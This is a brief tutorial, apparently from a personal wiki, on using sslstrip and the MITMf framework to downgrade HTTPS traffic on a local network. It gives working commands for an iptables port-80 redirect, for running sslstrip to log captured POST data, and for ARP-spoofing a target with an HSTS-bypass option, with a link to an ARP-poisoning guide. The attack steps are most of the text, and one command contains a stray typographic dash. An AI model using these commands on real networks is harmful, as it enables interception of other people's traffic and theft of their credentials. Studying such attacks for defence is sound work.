https://tools.kali.org/information-gathering/sslstrip

> sslstrip is a tool that transparently hijacks HTTP traffic on a network, watch for HTTPS links and redirects, and then map those links into look-alike HTTP links or homograph-similar HTTPS links.

sslstrip can fail against [HSTS](https://en.wikipedia.org/wiki/HTTP_Strict_Transport_Security).

#### 1. modify iptables.

[iptables](https://wiki.archlinux.org/index.php/iptables) is used to configure the Linux firewall.

Set an inbound rule to forward TCP segments from port 80 (HTTP) to another port (one which sslstrip will listen on).

```bash
iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT -–to-port 10000
```

#### 2. Establish a MitM. 

https://github.com/jennydaman/twlinux/wiki/Man-in-the-Middle-(MitM)-Attack-%E2%80%93-ARP-Poisoning

#### 3. Exploit using sslstrip

```bash
sslstrip -w sslstrip.log -l 10000
```

POSTs over SSL/TLS will be written to `sslstrip.log`.

# MitM Framework

We're on the forefront of the cyber-security arms-race.

sslstrip+ (sslstrip2) attempts to overcome HSTS. It is ineffective against updated browsers and systems.

```bash
mitmf -i eth0 --gateway 192.168.0.1 --arp --spoof --target 192.168.0.4 -k –-hsts
```

*****

Based on

https://www.cybrary.it/0p3n/using-sslstrip-in-kali-linux/